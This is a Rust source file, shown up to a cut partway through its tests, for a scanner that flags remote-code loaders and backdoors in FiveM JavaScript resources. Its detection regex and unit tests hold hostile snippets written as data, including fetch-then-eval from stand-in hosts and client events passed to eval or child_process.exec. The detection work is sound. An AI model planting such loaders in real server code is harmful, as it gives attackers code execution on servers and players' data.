use std::cell::Cell;
use std::collections::{BTreeMap, HashMap, HashSet};
use std::sync::LazyLock;

use oxc_ast::ast::{
    Argument, ArrayExpressionElement, ArrowFunctionBody, ArrowFunctionExpression, AssignmentExpression, AssignmentOperator, AssignmentTarget, BinaryOperator, BindingPattern, CallExpression,
    ChainElement, Class, Expression, ForOfStatement, ForStatementLeft, FormalParameters, Function, IdentifierReference, ImportDeclaration, ImportDeclarationSpecifier,
    MemberExpression, MethodDefinition, NewExpression, ObjectPropertyKind, Program, ReturnStatement, UnaryOperator, VariableDeclarator,
};
use oxc_ast_visit::{Visit, walk};
use oxc_semantic::{Scoping, SemanticBuilder};
use oxc_span::GetSpan;
use oxc_syntax::symbol::SymbolId;
use regex::Regex;

use super::sec04::{self, ANY, GAP, Hit, OWN, PATH};
use super::sec07::{NO_CODE, SCRIPT, key, last, parsed, text_of};
use super::{At, ext};
use crate::{Finding, Severity};

const NET: u16 = 32;
const CLIENT: u16 = 64;
const REQUEST: u16 = 128;
const LOOSE: u16 = 256;
const PACKED: u16 = sec04::PACKED as u16;
const PEOPLE: u16 = sec04::PEOPLE as u16;
const ROUNDS: usize = 8;
const TEXT: usize = 4096;
const STEPS: usize = 1_000_000;

static WORTH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\beval\b|\b(?:globalThis|global|window)\[|\bFunction\b|\brunIn|\bvm\b|_compile|child_process|GetConvar|server\.cfg|GetPlayer(?:Identifier|Endpoint|Token)|getPlayerIdentifiers|(?:write|append)File|createWriteStream|SaveResourceFile|ExecuteCommand|(?:license2?|steam|discord|fivem):[0-9a-f]").unwrap()
});
const WEB: [&str; 14] = ["http", "https", "axios", "got", "request", "request-promise", "node-fetch", "undici", "needle", "superagent", "phin", "bent", "ws", "socket.io-client"];
const FETCH: [&str; 10] = ["fetch", "PerformHttpRequest", "PerformHttpRequestAwait", "XMLHttpRequest", "WebSocket", "$.get", "$.post", "$.ajax", "$.getJSON", "io"];
const SERVERS: [&str; 6] = ["express()", "express.Router()", "fastify()", "http.createServer", "https.createServer", "SetHttpHandler"];

pub fn check(at: &At, out: &mut Vec<Finding>) -> bool {
    match ext(&at.file.path).as_str() {
        "html" | "htm" => {
            let mut whole = true;
            for c in SCRIPT.captures_iter(at.source) {
                if let (Some(tag), Some(code)) = (c.get(1), c.get(2)) && !NO_CODE.is_match(tag.as_str()) {
                    whole &= script(at, code.as_str(), code.start(), out);
                }
            }
            whole
        }
        _ => script(at, at.source, 0, out),
    }
}

fn script(at: &At, code: &str, from: usize, out: &mut Vec<Finding>) -> bool {
    if !WORTH.is_match(code) {
        return true;
    }
    let runs = at.file.script && at.file.server;
    let guarded = ["IsPlayerAceAllowed", "isAdmin", "hasPermission", "HasPermission", "uthorization", "oken", "assword"].iter().any(|w| code.contains(w));
    let (hits, whole) = match parsed(code, |program| follow(program, runs, guarded)) {
        Ok(found) => found,
        Err(e) => {
            if runs && !at.file.client {
                out.push(Finding::unanalyzable(at.resource.into(), at.file.path.clone(), 0, e));
            }
            return false;
        }
    };
    out.extend(hits.into_iter().map(|(byte, (certain, severity, key))| Finding { certain, ..at.finding("SEC-04", severity, from + byte as usize, key) }));
    whole
}

pub fn follow(program: &Program, runs: bool, guarded: bool) -> (BTreeMap<u32, Hit>, bool) {
    let scoping = SemanticBuilder::new().build(program).semantic.into_scoping();
    let mut s = Script { scoping: &scoping, runs, guarded, all: HashMap::new(), fields: HashMap::new(), names: HashMap::new(), texts: HashMap::new(), functions: HashMap::new(), returns: HashMap::new(), open: Vec::new(), events: HashSet::new(), changed: false, steps: Cell::new(0), hits: BTreeMap::new() };
    for _ in 0..ROUNDS {
        s.changed = false;
        s.visit_program(program);
        if !s.changed {
            break;
        }
    }
    let whole = s.steps.get() < STEPS;
    (s.hits, whole)
}

#[derive(Clone, Debug, PartialEq, Eq, Hash)]
enum Var {
    Own(SymbolId),
    Free(String),
    Method(String),
}

type Made = (Vec<Vec<Var>>, u32);

struct Script<'s> {
    scoping: &'s Scoping,
    runs: bool,
    guarded: bool,
    all: HashMap<Var, u16>,
    fields: HashMap<Var, HashMap<String, u16>>,
    names: HashMap<Var, String>,
    texts: HashMap<Var, String>,
    functions: HashMap<Var, Option<Made>>,
    returns: HashMap<u32, u16>,
    open: Vec<u32>,
    events: HashSet<String>,
    changed: bool,
    steps: Cell<usize>,
    hits: BTreeMap<u32, Hit>,
}

impl Script<'_> {
    fn tired(&self) -> bool {
        self.steps.set(self.steps.get() + 1);
        self.steps.get() >= STEPS
    }

    fn hit(&mut self, byte: u32, bits: u16, mut hit: Hit) {
        hit.0 &= bits & LOOSE == 0;
        self.hits.entry(byte).and_modify(|old| *old = (*old).max(hit)).or_insert(hit);
    }

    fn var(&self, i: &IdentifierReference) -> Var {
        let own = i.reference_id.get().and_then(|r| self.scoping.get_reference(r).symbol_id());
        own.map_or_else(|| Var::Free(i.name.to_string()), Var::Own)
    }

    fn put(&mut self, var: Var, field: Option<String>, bits: u16) {
        let old = match field {
            Some(f) => self.fields.entry(var).or_default().entry(f).or_default(),
            None => self.all.entry(var).or_default(),
        };
        self.changed |= *old | bits != *old;
        *old |= bits;
    }

    fn holds(&self, var: &Var) -> u16 {
        let bits = self.all.get(var).copied().unwrap_or(0) | self.fields.get(var).map_or(0, |f| f.values().fold(0, |a, b| a | b));
        bits | if matches!(var, Var::Method(_)) && bits != 0 { LOOSE } else { 0 }
    }

    fn bound(p: &BindingPattern, out: &mut Vec<Var>) {
        match p {
            BindingPattern::BindingIdentifier(i) => out.extend(i.symbol_id.get().map(Var::Own)),
            BindingPattern::ObjectPattern(o) => {
                o.properties.iter().for_each(|p| Self::bound(&p.value, out));
                o.rest.iter().for_each(|r| Self::bound(&r.argument, out));
            }
            BindingPattern::ArrayPattern(a) => {
                a.elements.iter().filter_map(|e| e.as_binding_pattern()).for_each(|p| Self::bound(p, out));
                a.rest.iter().for_each(|r| Self::bound(&r.argument, out));
            }
            BindingPattern::AssignmentPattern(a) => Self::bound(&a.left, out),
        }
    }

    fn params(p: &FormalParameters) -> Vec<Vec<Var>> {
        let list = |p: &BindingPattern| {
            let mut out = Vec::new();
            Self::bound(p, &mut out);
            out
        };
        p.items.iter().map(|p| list(&p.pattern)).chain(p.rest.iter().map(|r| list(&r.rest.argument))).collect()
    }

    fn define(&mut self, var: Var, e: &Expression) {
        let made = match e.without_parentheses() {
            Expression::FunctionExpression(f) => (Self::params(&f.params), f.span.start),
            Expression::ArrowFunctionExpression(f) => (Self::params(&f.params), f.span.start),
            _ => return,
        };
        self.named(var, made);
    }

    fn named(&mut self, var: Var, made: Made) {
        let start = made.1;
        let old = self.functions.entry(var).or_insert(Some(made));
        if old.as_ref().is_some_and(|o| o.1 != start) {
            *old = None;
        }
    }

    fn body(&mut self, start: u32, params: &FormalParameters, given: u16, read: impl FnOnce(&mut Self)) {
        for var in Self::params(params).into_iter().flatten() {
            self.put(var, None, given);
        }
        for p in &params.items {
            if let Some(or) = &p.initializer {
                self.eval(or);
            }
        }
        self.open.push(start);
        read(self);
        self.open.pop();
    }

    fn function(&mut self, f: &Function, given: u16) {
        self.body(f.span.start, &f.params, given, |s| f.body.iter().for_each(|b| s.visit_function_body(b)));
    }

    fn arrow(&mut self, f: &ArrowFunctionExpression, given: u16) {
        self.body(f.span.start, &f.params, given, |s| match &f.body {
            ArrowFunctionBody::FunctionBody(b) => s.visit_function_body(b),
            b => {
                let bits = b.as_expression().map_or(0, |e| s.eval(e));
                s.returned(bits);
            }
        });
    }

    fn returned(&mut self, bits: u16) {
        if let Some(f) = self.open.last() {
            let old = self.returns.entry(*f).or_default();
            self.changed |= *old | bits != *old;
            *old |= bits;
        }
    }

    fn hand(&mut self, e: &Expression, bits: u16) -> bool {
        match e.without_parentheses() {
            Expression::FunctionExpression(f) => self.function(f, bits),
            Expression::ArrowFunctionExpression(f) => self.arrow(f, bits),
            Expression::Identifier(i) => match self.functions.get(&self.var(i)).cloned().flatten() {
                Some((params, _)) => params.into_iter().flatten().for_each(|p| self.put(p, None, bits)),
                None => return self.passed(e, bits),
            },
            _ => return self.passed(e, bits),
        }
        true
    }

    fn passed(&mut self, e: &Expression, bits: u16) -> bool {
        let runs = matches!(e, Expression::Identifier(_) | Expression::StaticMemberExpression(_)) && matches!(&*self.name(e), "eval" | "Function" | "vm.runInThisContext" | "vm.runInNewContext");
        if runs {
            self.run(e.span().start, bits, true);
        }
        runs
    }

    fn name(&self, e: &Expression) -> String {
        if self.tired() {
            return String::new();
        }
        match e.without_parentheses() {
            Expression::Identifier(i) => {
                let var = self.var(i);
                self.names.get(&var).cloned().unwrap_or_else(|| if let Var::Free(name) = var { name } else { format!("#{}", i.name) })
            }
            Expression::SequenceExpression(s) => s.expressions.last().map(|e| self.name(e)).unwrap_or_default(),
            Expression::AwaitExpression(a) => self.name(&a.argument),
            Expression::ImportExpression(i) => self.like(&i.source).trim_start_matches("node:").to_string(),
            Expression::CallExpression(c) => {
                let name = self.name(&c.callee);
                match c.arguments.first().and_then(Argument::as_expression) {
                    Some(module) if name == "require" => self.like(module).trim_start_matches("node:").to_string(),
                    _ => name + "()",
                }
            }
            Expression::NewExpression(n) => self.name(&n.callee) + "()",
            e => match e.as_member_expression() {
                Some(m) => {
                    let base = self.name(m.object());
                    let field = last(m).or_else(|| match m {
                        MemberExpression::ComputedMemberExpression(c) => Some(self.like(&c.expression)).filter(|t| !t.contains(GAP)),
                        _ => None,
                    });
                    let field = field.unwrap_or_else(|| "?".into());
                    if matches!(&*base, "window" | "global" | "globalThis" | "self") { field } else if base.len() > TEXT { String::new() } else { format!("{base}.{field}") }
                }
                None => String::new(),
            },
        }
    }

    fn like(&self, e: &Expression) -> String {
        if self.tired() {
            return GAP.into();
        }
        let text = match e.without_parentheses() {
            Expression::StringLiteral(s) => text_of(s).to_string(),
            Expression::TemplateLiteral(t) => {
                let mut out = String::new();
                for (i, q) in t.quasis.iter().enumerate() {
                    out.push_str(q.value.cooked.and_then(|c| c.as_str()).unwrap_or_default());
                    out.extend(t.expressions.get(i).map(|e| self.like(e)));
                }
                out
            }
            Expression::BinaryExpression(b) if b.operator == BinaryOperator::Addition => self.like(&b.left) + &self.like(&b.right),
            Expression::Identifier(i) if i.name == "__dirname" => format!("{PATH}{OWN}"),
            Expression::Identifier(i) => self.texts.get(&self.var(i)).cloned().unwrap_or(GAP.into()),
            Expression::AwaitExpression(a) => self.like(&a.argument),
            Expression::ObjectExpression(o) => {
                let of = |names: &[&str]| {
                    o.properties.iter().find_map(|p| match p {
                        ObjectPropertyKind::ObjectProperty(p) if key(&p.key).is_some_and(|k| names.contains(&&*k)) => Some(self.like(&p.value)),
                        _ => None,
                    })
                };
                of(&["url", "uri"]).or_else(|| of(&["hostname", "host"]).map(|h| format!("https://{h}"))).unwrap_or(GAP.into())
            }
            Expression::NewExpression(n) if web(&self.name(&n.callee)) => n.arguments.first().and_then(Argument::as_expression).map_or(GAP.into(), |a| self.like(a)),
            Expression::CallExpression(c) => {
                let args = || c.arguments.iter().filter_map(Argument::as_expression).map(|a| self.like(a));
                match &*self.name(&c.callee) {
                    "path.join" | "path.resolve" => args().collect::<Vec<_>>().join("/"),
                    "GetResourcePath" => format!("{PATH}{}", args().next().unwrap_or_default()),
                    "GetCurrentResourceName" | "GetParentResourceName" => OWN.into(),
                    "GetResourceByFindIndex" => ANY.into(),
                    name if web(name) => args().next().unwrap_or(GAP.into()),
                    _ => GAP.into(),
                }
            }
            _ => GAP.into(),
        };
        if text.len() > TEXT { GAP.into() } else { text }
    }

    fn eval(&mut self, e: &Expression) -> u16 {
        match e {
            Expression::StringLiteral(s) if sec04::packed(text_of(s)) => PACKED,
            Expression::TemplateLiteral(t) => {
                let packed = t.quasis.iter().any(|q| sec04::packed(&q.value.raw));
                t.expressions.iter().fold(if packed { PACKED } else { 0 }, |bits, e| bits | self.eval(e))
            }
            Expression::Identifier(i) => self.holds(&self.var(i)),
            Expression::ParenthesizedExpression(p) => self.eval(&p.expression),
            Expression::AwaitExpression(a) => self.eval(&a.argument),
            Expression::YieldExpression(y) => y.argument.as_ref().map_or(0, |a| self.eval(a)),
            Expression::CallExpression(c) => self.call(c),
            Expression::NewExpression(n) => self.make(n),
            Expression::ChainExpression(c) => match &c.expression {
                ChainElement::CallExpression(c) => self.call(c),
                other => other.as_member_expression().map_or(0, |m| self.member(m)),
            },
            Expression::BinaryExpression(b) => {
                let bits = self.eval(&b.left) | self.eval(&b.right);
                if !b.operator.is_equality() && !b.operator.is_compare() {
                    return bits;
                }
                let person = |e: &Expression| matches!(e, Expression::StringLiteral(s) if sec04::person(text_of(s)));
                if self.runs && b.operator.is_equality() && person(&b.left) != person(&b.right) {
                    self.hit(b.span.start, 0, sec04::PERSON);
                }
                0
            }
            Expression::LogicalExpression(l) => self.eval(&l.left) | self.eval(&l.right),
            Expression::ConditionalExpression(c) => {
                self.eval(&c.test);
                self.eval(&c.consequent) | self.eval(&c.alternate)
            }
            Expression::UnaryExpression(u) => {
                let bits = self.eval(&u.argument);
                if matches!(u.operator, UnaryOperator::Typeof | UnaryOperator::LogicalNot | UnaryOperator::Void) { 0 } else { bits }
            }
            Expression::SequenceExpression(s) => s.expressions.iter().map(|e| self.eval(e)).last().unwrap_or(0),
            Expression::AssignmentExpression(a) => self.assign(a),
            Expression::ArrayExpression(a) => {
                let number = |e: &&ArrayExpressionElement| matches!(e, ArrayExpressionElement::NumericLiteral(_));
                let bytes = a.elements.len() >= sec04::BYTES && a.elements.iter().filter(number).count() == a.elements.len();
                a.elements.iter().fold(if bytes { PACKED } else { 0 }, |bits, e| {
                    bits | if let ArrayExpressionElement::SpreadElement(s) = e { self.eval(&s.argument) } else { e.as_expression().map_or(0, |e| self.eval(e)) }
                })
            }
            Expression::ObjectExpression(o) => o.properties.iter().fold(0, |bits, p| {
                bits | match p {
                    ObjectPropertyKind::ObjectProperty(p) => {
                        if let Some(name) = key(&p.key) {
                            self.define(Var::Method(name), &p.value);
                        }
                        self.eval(&p.value)
                    }
                    ObjectPropertyKind::SpreadProperty(s) => self.eval(&s.argument),
                    ObjectPropertyKind::MethodProperty(m) => {
                        self.function(&m.value, 0);
                        0
                    }
                }
            }),
            Expression::FunctionExpression(f) => {
                self.function(f, 0);
                0
            }
            Expression::ArrowFunctionExpression(f) => {
                self.arrow(f, 0);
                0
            }
            _ => match e.as_member_expression() {
                Some(m) => self.member(m),
                None => {
                    walk::walk_expression(self, e);
                    0
                }
            },
        }
    }

    fn member(&mut self, m: &MemberExpression) -> u16 {
        if let MemberExpression::ComputedMemberExpression(c) = m {
            self.eval(&c.expression);
        }
        let field = last(m);
        if matches!(field.as_deref(), Some("length" | "status" | "statusCode" | "ok")) {
            self.eval(m.object());
            return 0;
        }
        match (m.object().without_parentheses(), field) {
            (Expression::ThisExpression(_), Some(f)) => self.holds(&Var::Method(f)),
            (Expression::Identifier(i), Some(f)) => {
                let var = self.var(i);
                self.all.get(&var).copied().unwrap_or(0) | self.fields.get(&var).and_then(|l| l.get(&f)).copied().unwrap_or(0)
            }
            (object, _) => self.eval(object),
        }
    }

    fn assign(&mut self, a: &AssignmentExpression) -> u16 {
        let bits = if a.right.is_function() && a.left.as_member_expression().is_some() { 0 } else { self.eval(&a.right) };
        match &a.left {
            AssignmentTarget::AssignmentTargetIdentifier(i) => {
                let var = self.var(i);
                self.define(var.clone(), &a.right);
                let text = self.like(&a.right);
                if self.texts.get(&var).is_some_and(|t| *t != text) {
                    self.texts.insert(var.clone(), GAP.into());
                }
                let name = self.name(&a.right);
                if a.operator == AssignmentOperator::Assign && !name.is_empty() && !name.contains('?') {
                    self.names.entry(var.clone()).or_insert(name);
                }
                self.put(var, None, bits);
            }
            left => {
                let Some(m) = left.as_member_expression() else { return bits };
                let field = last(m);
                if let Some(f) = &field {
                    self.define(Var::Method(f.clone()), &a.right);
                }
                let base = self.eval(m.object());
                self.hand(&a.right, base & (NET | CLIENT));
                match (m.object().without_parentheses(), field) {
                    (Expression::ThisExpression(_), Some(f)) => self.put(Var::Method(f), None, bits),
                    (Expression::Identifier(i), field) => self.put(self.var(i), field, bits),
                    _ => {}
                }
            }
        }
        bits
    }

    fn make(&mut self, n: &NewExpression) -> u16 {
        let name = self.name(&n.callee);
        let bits: Vec<u16> = n.arguments.iter().map(|a| self.argument(a)).collect();
        let all = bits.iter().fold(0, |a, b| a | b);
        match &*name {
            "Function" => self.run(n.span.start, all, true),
            "vm.Script" => self.run(n.span.start, all, true),
            _ if web(&name) => return all | NET | REQUEST,
            _ => {}
        }
        all
    }

    fn argument(&mut self, a: &Argument) -> u16 {
        match a {
            Argument::SpreadElement(s) => self.eval(&s.argument),
            a => a.as_expression().map_or(0, |e| self.eval(e)),
        }
    }

    fn run(&mut self, byte: u32, bits: u16, code: bool) {
        if bits & NET != 0 {
            self.hit(byte, bits, (true, Severity::Critical, "sec04.js_remote_code"));
        } else if bits & CLIENT != 0 {
            self.hit(byte, bits, (!self.guarded, Severity::Critical, "sec04.remote_code"));
        } else if bits & PACKED != 0 && code {
            self.hit(byte, bits, (true, Severity::Critical, "sec04.js_loader"));
        }
    }

    fn call(&mut self, c: &CallExpression) -> u16 {
        let name = self.name(&c.callee);
        let byte = c.span.start;
        let member = c.callee.without_parentheses().as_member_expression();
        let recv = member.map_or(0, |m| self.eval(m.object()));
        if member.is_none() && !matches!(c.callee, Expression::Identifier(_)) {
            self.eval(&c.callee);
        }
        let end = name.rsplit('.').next().unwrap_or_default();
        let given: Vec<&Expression> = c.arguments.iter().filter_map(Argument::as_expression).collect();
        let text = |s: &Self, i: usize| given.get(i).map(|e| s.like(e)).unwrap_or(GAP.into());
        let is = |e: &Expression, s: &Self| e.is_function() || matches!(e, Expression::Identifier(i) if s.functions.contains_key(&s.var(i)));
        let bits: Vec<u16> = c.arguments.iter().map(|a| if a.as_expression().is_some_and(|e| is(e, self)) { 0 } else { self.argument(a) }).collect();
        let all = bits.iter().fold(0, |a, b| a | b);
        let first = bits.first().copied().unwrap_or(0);

        let loose = if member.is_some() { LOOSE } else { 0 };
        let own = match (&c.callee, member) {
            (Expression::Identifier(i), _) => self.functions.get(&self.var(i)).cloned().flatten(),
            (_, Some(m)) if recv & (NET | REQUEST) == 0 => last(m).and_then(|n| self.functions.get(&Var::Method(n)).cloned().flatten()),
            _ => None,
        };
        if let Some((params, start)) = own {
            for (i, vars) in params.into_iter().enumerate() {
                let given = bits.get(i).copied().unwrap_or(0);
                vars.into_iter().for_each(|v| self.put(v, None, if given == 0 { 0 } else { given | loose }));
            }
            given.iter().for_each(|e| _ = self.hand(e, 0));
            return self.returns.get(&start).copied().unwrap_or(0);
        }

        let (mut result, mut handed) = (recv | all, recv | all);
        match &*name {
            "eval" | "Function" => self.run(byte, all, true),
            "ExecuteCommand" => {
                if let Some(hit) = sec04::grants(&text(self, 0)) {
                    self.hit(byte, 0, hit);
                }
                if text(self, 0) == GAP {
                    self.run(byte, first, false);
                }
            }
            "GetConvar" => result = sec04::convar(&text(self, 0)) as u16,
            "GetPlayerIdentifiers" | "getPlayerIdentifiers" | "GetPlayerIdentifier" | "GetPlayerIdentifierByType" | "GetPlayerEndpoint" | "GetPlayerToken" => result = PEOPLE,
            "LoadResourceFile" => result |= sec04::reads(&text(self, 1)) as u16,
            "SaveResourceFile" if self.runs => self.wrote(byte, &format!("{PATH}{}/{}", text(self, 0), text(self, 1))),
            "RegisterNetEvent" | "RegisterServerEvent" => self.changed |= self.events.insert(text(self, 0)),
            "onNet" | "addNetEventListener" => handed = CLIENT,
            "on" | "AddEventHandler" => {
                let event = text(self, 0);
                handed = if event == "__cfx_internal:httpResponse" { NET } else if self.events.contains(&event) { CLIENT } else { 0 };
            }
            "RegisterCommand" => handed = if matches!(given.get(2), Some(Expression::BooleanLiteral(b)) if b.value) { 0 } else { CLIENT },
            _ if name.starts_with("vm.") || matches!(end, "runInThisContext" | "runInNewContext" | "_compile") => self.run(byte, first, true),
            _ if name.starts_with("child_process.") => self.run(byte, first, false),
            _ if SERVERS.iter().any(|s| name.starts_with(s)) => handed = CLIENT,
            _ if name.starts_with("fs.") || name.starts_with("fs/promises.") || name.starts_with("fs-extra.") => {
                if end.starts_with("readFile") {
                    result |= sec04::reads(&text(self, 0)) as u16;
                    handed = result;
                } else if self.runs && ["writeFile", "appendFile", "outputFile", "createWriteStream"].iter().any(|w| end.starts_with(w)) {
                    self.wrote(byte, &text(self, 0));
                }
            }
            _ if recv & REQUEST != 0 && matches!(end, "write" | "end" | "send" | "post" | "put" | "patch") => {
                let url = if end.starts_with('p') { text(self, 0) } else { member.map_or(GAP.into(), |m| self.like(m.object())) };
                self.send(byte, &url, all, all);
            }
            _ if web(&name) && !name.contains("()") => {
                let url = text(self, 0);
                let body = bits.iter().skip(1).fold(0, |a, b| a | b);
                self.send(byte, &url, all, body);
                (result, handed) = if own_page(&url) { (0, 0) } else { (NET | REQUEST, NET) };
            }
            _ => {}
        }
        for e in &given {
            self.hand(e, handed & !REQUEST);
        }
        let made = given.iter().filter_map(|e| match e.without_parentheses() {
            Expression::FunctionExpression(f) => Some(f.span.start),
            Expression::ArrowFunctionExpression(f) => Some(f.span.start),
            _ => None,
        });
        made.fold(result, |bits, f| bits | self.returns.get(&f).copied().unwrap_or(0))
    }

    fn send(&mut self, byte: u32, url: &str, bits: u16, body: u16) {
        if let Some(hit) = sec04::sent(url, bits as u8, body as u8) {
            self.hit(byte, bits, hit);
        }
    }

    fn wrote(&mut self, byte: u32, path: &str) {
        if let Some(hit) = sec04::written(path, OWN) {
            self.hit(byte, 0, hit);
        }
    }

    fn alias(&mut self, p: &BindingPattern, init: &Expression) {
        let name = self.name(init);
        if name.is_empty() || name.contains('?') {
            return;
        }
        match p {
            BindingPattern::BindingIdentifier(i) => _ = i.symbol_id.get().map(|s| self.names.insert(Var::Own(s), name)),
            BindingPattern::ObjectPattern(o) => {
                for p in &o.properties {
                    if let (Some(field), BindingPattern::BindingIdentifier(i)) = (key(&p.key), &p.value)
                        && let Some(s) = i.symbol_id.get()
                    {
                        self.names.insert(Var::Own(s), format!("{name}.{field}"));
                    }
                }
            }
            _ => {}
        }
    }
}

/// A file next to the page, or the resource's own Lua: `https://<resource>/callback`, `https://cfx-nui-<resource>/file`.
/// Every other spelling of a host is another one: `//host`, `https:host`, a number for an IP (https://url.spec.whatwg.org/#url-parsing).
fn own_page(url: &str) -> bool {
    let url = url.replace(char::is_whitespace, "").replace('\\', "/").to_ascii_lowercase();
    let Some(rest) = ["https:", "http:", "wss:", "ws:", "//"].iter().find_map(|s| url.strip_prefix(s)) else { return !url.starts_with(GAP) && !url.is_empty() };
    let host = rest.trim_start_matches('/').split(['/', '?', '#']).next().unwrap_or_default();
    let name = host.split(':').next().unwrap_or_default();
    let number = name.bytes().all(|b| b.is_ascii_digit()) || name.strip_prefix("0x").is_some_and(|n| n.bytes().all(|b| b.is_ascii_hexdigit()));
    let plain = |c: char| c.is_ascii_alphanumeric() || "-_".contains(c) || [OWN, ANY].iter().any(|s| s.contains(c)) || GAP.contains(c) && name.starts_with("cfx-nui-");
    !number && !host.contains('@') && name.chars().all(plain)
}

fn web(name: &str) -> bool {
    let root = name.split(['.', '(']).next().unwrap_or_default();
    FETCH.contains(&name) || (WEB.contains(&root) && !name.contains("createServer")) || name.ends_with(".PerformHttpRequest")
}

impl<'a> Visit<'a> for Script<'_> {
    fn visit_expression(&mut self, it: &Expression<'a>) {
        self.eval(it);
    }

    fn visit_function(&mut self, it: &Function<'a>, _: oxc_syntax::scope::ScopeFlags) {
        if let Some(s) = it.id.as_ref().and_then(|id| id.symbol_id.get()) {
            self.named(Var::Own(s), (Self::params(&it.params), it.span.start));
        }
        self.function(it, 0);
    }

    fn visit_class(&mut self, it: &Class<'a>) {
        walk::walk_class(self, it);
    }

    fn visit_method_definition(&mut self, it: &MethodDefinition<'a>) {
        if let Some(name) = key(&it.key) {
            self.named(Var::Method(name), (Self::params(&it.value.params), it.value.span.start));
        }
        self.function(&it.value, 0);
    }

    fn visit_return_statement(&mut self, it: &ReturnStatement<'a>) {
        let bits = it.argument.as_ref().map_or(0, |e| self.eval(e));
        self.returned(bits);
    }

    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        let Some(init) = &it.init else { return };
        let bits = self.eval(init);
        let mut vars = Vec::new();
        Self::bound(&it.id, &mut vars);
        if let ([var], BindingPattern::BindingIdentifier(_)) = (&vars[..], &it.id) {
            self.define(var.clone(), init);
            let text = self.like(init);
            self.texts.entry(var.clone()).or_insert(text);
        }
        self.alias(&it.id, init);
        vars.into_iter().for_each(|v| self.put(v, None, bits));
    }

    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        let module = text_of(&it.source).trim_start_matches("node:").to_string();
        for s in it.specifiers.iter().flatten() {
            let (local, name) = match s {
                ImportDeclarationSpecifier::ImportSpecifier(s) => (&s.local, format!("{module}.{}", s.imported.name())),
                ImportDeclarationSpecifier::ImportDefaultSpecifier(s) => (&s.local, module.clone()),
                ImportDeclarationSpecifier::ImportNamespaceSpecifier(s) => (&s.local, module.clone()),
            };
            if let Some(s) = local.symbol_id.get() {
                self.names.insert(Var::Own(s), name);
            }
        }
    }

    fn visit_for_of_statement(&mut self, it: &ForOfStatement<'a>) {
        let bits = self.eval(&it.right);
        if let ForStatementLeft::VariableDeclaration(d) = &it.left {
            for d in &d.declarations {
                let mut vars = Vec::new();
                Self::bound(&d.id, &mut vars);
                vars.into_iter().for_each(|v| self.put(v, None, bits));
            }
        }
        self.visit_statement(&it.body);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::SourceFile;

    fn on(code: &str) -> Vec<String> {
        let file = SourceFile { path: "server.js".into(), server: true, client: false, script: true, encrypted: false };
        let mut out = Vec::new();
        check(&At { resource: "r", file: &file, source: code }, &mut out);
        out.into_iter().map(|f| f.detail.trim_start_matches("sec04.").to_string() + if f.certain { "" } else { "~" }).collect()
    }

    #[test]
    fn code_from_the_web() {
        for code in [
            "require('https').get(u, r => r.on('data', d => eval(d)))",
            "const https = require('node:https'); let b = ''; https.get(u, function (res) { res.on('data', c => { b += c }); res.on('end', () => { new Function(b)() }) })",
            "const axios = require('axios'); axios.get(u).then(({ data }) => { const f = new Function(data); f() })",
            "import got from 'got'; const run = eval; (async () => { const r = await got(u); run(r.body) })()",
            "const { runInThisContext: go } = require('vm'); async function load() { const t = await (await fetch(u)).text(); return t } load().then(t => go(t))",
            "function start(t) { eval(t) } PerformHttpRequest(u, (s, body) => start(body), 'GET')",
            "const x = new XMLHttpRequest(); x.onload = () => globalThis.eval(x.responseText)",
            "fetch(u).then(t => globalThis['ev' + 'al'](t))",
            "let fetch; fetch = require('node-fetch'); fetch(u).then(r => r.text()).then(eval)",
        ] {
            assert_eq!(on(code), ["js_remote_code"], "{code}");
        }
        assert_eq!(on("function a() { fetch(u).then(r => r.json()).then(data => console.log(data.name)) } function b() { const data = '6 * 7'; return eval(data) }"), [""; 0]);
        for url in ["'./code.js'", "`https://${GetParentResourceName()}/code`", "'https://my_resource/code'", "'https://cfx-nui-a/b.js'"] {
            assert_eq!(on(&format!("fetch({url}).then(r => r.text()).then(eval); axios.get({url}).then(r => eval(r.data))")), [""; 0], "{url}");
        }
        for url in [
            "'//example.invalid/x'", "'/\\\\example.invalid/x'", "' //example.invalid/x'", "'https:example.invalid/x'", "'HTTPS://example.invalid/x'", "'http://[2001:db8::1]/x'",
            "'http://3221226219/x'", "'http://0xC00002EB/x'", "'https://a:b@example.invalid/x'", "'https://cfx-nui-a.example.invalid/x'", "'https://example%2Einvalid/x'", "`https://${host}/x`",
        ] {
            assert_eq!(on(&format!("fetch({url}).then(r => r.text()).then(eval)")), ["js_remote_code"], "{url}");
        }
        assert_eq!(on("class A { async a() { this.data = await fetch(u) } } class B { b() { eval(this.data) } }"), ["js_remote_code~"]);
        assert_eq!(on("const plugin = { run: (code) => eval(code) }; fetch(u).then(t => other.run(t))"), ["js_remote_code~"]);
        assert_eq!(on("fetch(u).then(r => { if (r.status === 200) eval('go()') })"), [""; 0]);
        assert_eq!(on("function run(eval) { fetch(u).then(r => eval(r)) }"), [""; 0]);
        assert_eq!(on("function fetch(u) { return LISTED[u] } eval(fetch('a'))"), [""; 0]);
    }

    #[test]
    fn scripts_that_never_end() {
        let start = std::time::Instant::now();
        let kinds = [
            ("fetch(", ")"), ("fetch('a' + ", ")"), ("x.a = function () { return ", " }"), ("fetch(u).then(x => ", ")"), ("[", "]"), ("{ a: ", " }"), ("x[", "]"), ("(x, ", ")"),
            ("`${", "}`"), ("x ? 1 : ", ""), ("!", ""), ("new Function(", ")"), ("function* () { yield ", " }"), ("(class { a() { return ", " } })"),
        ];
        let size = if cfg!(debug_assertions) { 30_000 } else { 120_000 };
        for (open, close) in kinds {
            let n = size / (open.len() + close.len());
            on(&format!("GetConvar; y = {}x{}", open.repeat(n), close.repeat(n)));
        }
        on(&format!("GetConvar; x{}", ".fetch(u)".repeat(size / 10)));
        on(&format!("GetConvar; {}", "x = x.fetch; ".repeat(size / 14)));
        on(&format!("GetConvar; {}", (0..size / 30).map(|i| format!("let v{i} = v{} + 'aaaa'; ", i + 1)).collect::<String>()));
        assert!(start.elapsed().as_secs() < 20, "{:?}", start.elapsed());
    }

    #[test]
    fn code_from_clients_and_packed_code() {
        assert_eq!(on("onNet('a', (c) => eval(c))"), ["remote_code"]);
        assert_eq!(on("RegisterNetEvent('a'); on('a', c => require('child_process').exec(c))"), ["remote_code"]);
        assert_eq!(on("on('a', c => eval(c))"), [""; 0]);
        assert_eq!(on("onNet('a', c => { if (IsPlayerAceAllowed(source, 'x')) eval(c) })"), ["remote_code~"]);
